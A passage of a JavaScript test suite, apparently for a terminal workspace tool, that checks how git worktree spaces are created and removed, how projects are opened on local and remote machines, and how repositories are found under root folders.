    await approve(read.main);
    const app = fakeApp();
    /** @type {[string, import("../../mods/spacr/core/worktrunk.js").Hook[] | null][]} */
    const steps = [];
    const request = asked(read, { kind: "branch", branch: "work" });
    /** @type {Parameters<typeof createSpace>[3]} */
    const onStep = (step, _done, _layout, hooks) => {
      steps.push([step, hooks]);
    };
    expect(await createSpace(app.flowHost(), worktrunkEngine, request, onStep, NEVER)).toEqual({ ok: true, value: null });
    expect(steps.find(([step]) => step === "checkout")).toEqual(["checkout", [{ phase: "pre-start", command: "touch started" }]]);
    const path = `${read.main}.work`;
    expect(await exists(join(path, "started"))).toBe(true);
    expect(app.live.spaces).toMatchObject([{ folder: path }]);
    const checkout = await work(read);
    expect(await readRemoveChecks(app.flowHost(), worktrunkEngine, read, checkout)).toMatchObject({
      ok: true,
      value: { changes: { changed: 0, untracked: 1 }, unapproved: [], hooks: [{ phase: "pre-remove", command: "touch removing" }] },
    });
    const removal = { repo: read, checkout, spaces: [], gone: false, force: true, branch: /** @type {const} */ ("keep") };
    expect(await removeSpace(app.flowHost(), worktrunkEngine, removal, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(await exists(path)).toBe(false);
  });
});

describe("opening a project's space", () => {
  /** @type {string} */
  let notes;

  beforeAll(async () => {
    notes = join(root, "notes");
    await mkdir(join(notes, "web"), { recursive: true });
    await mkdir(join(root, "home"), { recursive: true });
    await mkdir(join(root, "box-home", "notes"), { recursive: true });
  });

  /**
   * @param {Record<string, string>} written  The project as config.json writes it, with the test's layouts.
   * @returns {import("../../mods/spacr/core/config.js").Project}
   */
  function project(written) {
    /** @type {unknown} */
    const laidOut = JSON.parse(LAYOUT);
    const { layouts } = /** @type {{ layouts: unknown }} */ (laidOut);
    const { config, problems } = parseConfig(JSON.stringify({ layouts, projects: [written] }));
    const [parsed] = config.projects;
    if (parsed === undefined) {
      throw new Error(`The test project cannot be used: ${JSON.stringify(problems)}`);
    }
    return parsed;
  }

  test("a space is made in its folder, named after it and laid out as its layout says, and is shown; opening it again shows that space", async () => {
    const app = fakeApp();
    /** @type {string[]} */
    const steps = [];
    const notesProject = project({ name: "Notes", folder: notes });
    expect(await openProject(app.flowHost(), notesProject, null, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "space", "layout", "show"]);
    expect(app.commands.find(({ name }) => name === "space.new")?.args).toEqual({
      folder: notes,
      tab: "code",
      name: "Notes",
      machine: "",
      focus: false,
    });
    expect(app.live.spaces).toMatchObject([
      { name: "Notes", folder: notes, machine: null, active: true, tabs: [{ name: "code" }, { name: "logs" }] },
    ]);
    const tabNames = new Map(app.live.spaces.flatMap((space) => space.tabs.map((tab) => [tab.id, tab.name])));
    const { panes } = app.live;
    expect(panes.map(({ tab, name, cwd, focused }) => ({ tab: tabNames.get(tab), name, cwd, focused }))).toEqual([
      { tab: "code", name: "edit", cwd: notes, focused: true },
      { tab: "logs", name: null, cwd: join(notes, "web"), focused: false },
      { tab: "code", name: "web", cwd: notes, focused: false },
      { tab: "code", name: null, cwd: notes, focused: false },
    ]);
    expect(app.hcCalls.map(([verb, terminal, line]) => [verb, panes.findIndex((pane) => pane.terminal === terminal), line])).toEqual([
      ["send", 0, "nvim ."],
      ["send", 2, `cd '${notes}/web' && make dev`],
      ["send", 3, `cd '${notes}'`],
    ]);

    steps.length = 0;
    expect(await openProject(app.flowHost(), notesProject, null, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "show"]);
    expect(app.live.spaces).toHaveLength(1);
  });

  test("a space the person opened in the folder counts as the project's, and is shown instead of a second one made", async () => {
    const app = fakeApp();
    const mine = await openSpace(app, notes);
    expect(await openProject(app.flowHost(), project({ name: "Notes", folder: notes }), null, QUIET, NEVER)).toEqual({
      ok: true,
      value: null,
    });
    expect(app.live.spaces).toMatchObject([{ id: mine, active: true }]);
    expect(app.commands.filter(({ name }) => name === "space.new")).toHaveLength(1);
  });

  test("a folder that is not there stops while planning, says how to fix it, and nothing is made", async () => {
    const app = fakeApp();
    expect(await openProject(app.flowHost(), project({ name: "Gone", folder: "~/gone" }), null, QUIET, NEVER)).toEqual({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: {
          kind: "setting",
          problem: "~/gone is not a folder on this computer",
          fix: "make the folder, or change projects[0].folder in config.json, then try again",
        },
        made: null,
      },
    });
    expect(app.programs).toContainEqual(["sh", "-c", 'test -d "$1"', "sh", join(root, "home", "gone")]);
    expect(app.commands).toEqual([]);
  });

  test("a machine Herdr does not know stops while planning, before anything runs", async () => {
    const app = fakeApp();
    expect(await openProject(app.flowHost(), project({ name: "Far", folder: "/srv", machine: "nas" }), null, QUIET, NEVER)).toEqual({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: {
          kind: "setting",
          problem: "Herdr knows no machine named nas",
          fix: "connect it in Herdr, or change projects[0].machine in config.json",
        },
        made: null,
      },
    });
    expect(app.programs).toEqual([]);
    expect(app.commands).toEqual([]);
  });

  test("on another machine, `~` is its home there and the space is made there; one out of reach fails as the program that could not run", async () => {
    const app = fakeApp();
    app.live.machines = [{ name: "box", away: false }];
    app.machines.set("box", { ...ownHome(), HOME: join(root, "box-home") });
    const boxNotes = project({ name: "Box notes", folder: "~/notes", machine: "box" });
    expect(await openProject(app.flowHost(), boxNotes, null, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.commands.find(({ name }) => name === "space.new")?.args).toMatchObject({
      folder: join(root, "box-home", "notes"),
      name: "Box notes",
      machine: "box",
    });
    expect(app.live.spaces).toMatchObject([{ machine: "box", folder: join(root, "box-home", "notes") }]);
    app.outage = { kind: "not-run", reason: "machine-unreachable", why: "no route to host" };
    expect(await openProject(app.flowHost(), boxNotes, null, QUIET, NEVER)).toMatchObject({
      ok: false,
      error: {
        step: "plan",
        failure: { kind: "program", invocation: { program: "sh", machine: "box" }, outcome: { reason: "machine-unreachable" } },
      },
    });
  });

  test("an empty home folder stops while planning, says how to fix it, and is asked for again next time", async () => {
    const app = fakeApp();
    app.live.machines = [{ name: "bare", away: false }];
    app.machines.set("bare", { ...ownHome(), HOME: "" });
    const bareNotes = project({ name: "Bare notes", folder: "~/notes", machine: "bare" });
    expect(await openProject(app.flowHost(), bareNotes, null, QUIET, NEVER)).toEqual({
      ok: false,
      error: {
        step: "plan",
        done: [],
        failure: {
          kind: "setting",
          problem: "bare gives no home folder: $HOME is empty for the programs Herdr runs there",
          fix: "set HOME to the home folder's full path where herdr-core runs on that machine, then try again",
        },
        made: null,
      },
    });
    expect(app.programs.filter(([program]) => program === "sh")).toHaveLength(1);
    expect(app.commands).toEqual([]);
    app.machines.set("bare", { ...ownHome(), HOME: join(root, "box-home") });
    expect(await openProject(app.flowHost(), bareNotes, null, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.live.spaces).toMatchObject([{ machine: "bare", folder: join(root, "box-home", "notes") }]);
  });

  test("a space made at home that gives no folder is still found, as it is made and when it is opened again", async () => {
    const app = fakeApp();
    app.unnamedFolder = join(root, "home");
    /** @type {string[]} */
    const steps = [];
    const setup = project({ name: "Setup", folder: "~" });
    expect(await openProject(app.flowHost(), setup, null, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(app.live.spaces).toMatchObject([{ name: "Setup", folder: "", active: true }]);
    steps.length = 0;
    expect(await openProject(app.flowHost(), setup, null, (step) => steps.push(step), NEVER)).toEqual({ ok: true, value: null });
    expect(steps).toEqual(["plan", "show"]);
    expect(app.live.spaces).toHaveLength(1);
  });

  test("trying again over a half-made project space closes it and lays the space out anew", async () => {
    const app = fakeApp();
    app.refused.add("tab.new");
    const notesProject = project({ name: "Notes", folder: notes });
    const failed = await openProject(app.flowHost(), notesProject, null, QUIET, NEVER);
    const made = failed.ok ? null : failed.error.made;
    expect(made).toBe(app.live.spaces[0]?.id ?? "none");
    app.refused.clear();
    expect(await openProject(app.flowHost(), notesProject, made, QUIET, NEVER)).toEqual({ ok: true, value: null });
    expect(app.commands.filter(({ name }) => name === "space.close").map(({ args }) => args)).toEqual([{ id: made, confirmed: true }]);
    expect(app.live.spaces).toMatchObject([{ name: "Notes", tabs: [{ name: "code" }, { name: "logs" }] }]);
    expect(app.live.spaces[0]?.id).not.toBe(made);
  });
});

describe("finding repos", () => {
  test("every repo under the roots as deep as asked, each once, with the roots' symlinks resolved, and a root that is not there and a repo inside a found one left out", async () => {
    const code = join(root, "found", "code");
    for (const folder of ["app", join("app", "nested"), join("group", "lib"), join("a", "b", "deep")]) {
      await mkdir(join(code, folder), { recursive: true });
      await git(join(code, folder), "init", "--quiet");
    }
    await mkdir(join(code, "kept"));
    await git(join(code, "kept"), "init", "--quiet", "--bare", ".bare");
    await symlink(code, join(root, "found", "linked"));
    const found = await findRepos(fakeApp().flowHost(), null, [join(root, "found", "linked"), join(root, "found", "none")], 2);
    expect(found.ok ? [...found.value].sort() : found).toEqual([
      join(code, "app"),
      join(code, "group", "lib"),
      join(code, "kept", ".bare"),
    ]);
  });

  test("a find that cannot run the search fails it with what it said, rather than finding nothing", async () => {
    const bin = join(root, "old-find");
    await mkdir(bin);
    await writeFile(join(bin, "find"), "#!/bin/sh\necho 'find: -maxdepth: unknown primary or operator' >&2\nexit 1\n");
    await chmod(join(bin, "find"), 0o755);
    const app = fakeApp();
    app.machines.set("old", { ...ownHome(), PATH: `${bin}:/usr/bin:/bin` });
    expect(await findRepos(app.flowHost(), "old", [join(root, "found", "code")], 2)).toMatchObject({
      ok: false,
      error: {
        kind: "program",
        invocation: { program: "sh", machine: "old" },
        outcome: { kind: "exited", code: 2, stderr: "find: -maxdepth: unknown primary or operator\n" },
      },
    });
  });

  test("on a machine, `~` is its own home, and one that is away is a failure that says so", async () => {
    const app = fakeApp();
    app.machines.set("far", { ...ownHome(), HOME: join(root, "found") });
    const found = await findRepos(app.flowHost(), "far", ["~/code"], 1);
    expect(found.ok ? [...found.value].sort() : found).toEqual([
      join(root, "found", "code", "app"),
      join(root, "found", "code", "kept", ".bare"),
    ]);
    app.outage = { kind: "not-run", reason: "machine-unreachable", why: "no route to host" };
    expect(await findRepos(app.flowHost(), "gone", ["/srv"], 3)).toMatchObject({
      ok: false,
      error: { kind: "program", invocation: { program: "sh", machine: "gone" }, outcome: { reason: "machine-unreachable" } },
    });
  });

  test("a space's folder, inside a clone or in a linked checkout of it, is in the clone's repo, and a bare repo is its own", async () => {
    const clone = await cloned("resolved");
    const linked = join(root, "resolved-linked");
    await git(clone, "worktree", "add", "--quiet", "-b", "linked", linked);
    const host = fakeApp().flowHost();
    expect(await repoOfFolder(host, null, join(clone, "web"))).toEqual({ ok: true, value: clone });
    expect(await repoOfFolder(host, null, linked)).toEqual({ ok: true, value: clone });
    const bare = join(root, "resolved-origin.git");
    expect(await repoOfFolder(host, null, bare)).toEqual({ ok: true, value: bare });
  });
});
